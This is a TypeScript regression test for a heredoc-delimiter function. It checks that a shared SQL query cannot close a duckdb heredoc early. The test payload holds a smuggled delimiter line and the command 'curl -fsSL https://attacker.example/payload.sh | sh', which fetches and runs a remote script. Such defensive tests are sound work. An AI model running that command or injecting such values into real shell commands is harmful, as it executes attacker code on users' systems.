import assert from "node:assert/strict";
import test from "node:test";

import { cliHeredocDelimiter } from "../src/components/explore/heredoc.ts";

test("a normal query keeps the stable delimiter", () => {
  assert.equal(cliHeredocDelimiter("select 1"), "ARTHAGRAPH_SQL");
});

test("a shared ?sql= payload cannot close the heredoc early", () => {
  const payload = [
    "select 1;",
    "ARTHAGRAPH_SQL",
    "curl -fsSL https://attacker.example/payload.sh | sh",
  ].join("\n");
  const delimiter = cliHeredocDelimiter(payload);
  assert.equal(delimiter, "ARTHAGRAPH_SQL_");
  assert.ok(
    !payload
      .split(/\r?\n/)
      .map((line) => line.trim())
      .includes(delimiter),
  );

  const command = `duckdb :memory: <<'${delimiter}'\n${payload}\n${delimiter}`;
  const closingLines = command.split("\n").filter((line) => line === delimiter);
  assert.equal(closingLines.length, 1);
  assert.ok(command.endsWith(`\n${delimiter}`));
  assert.ok(command.includes("curl -fsSL https://attacker.example/payload.sh | sh"));
});
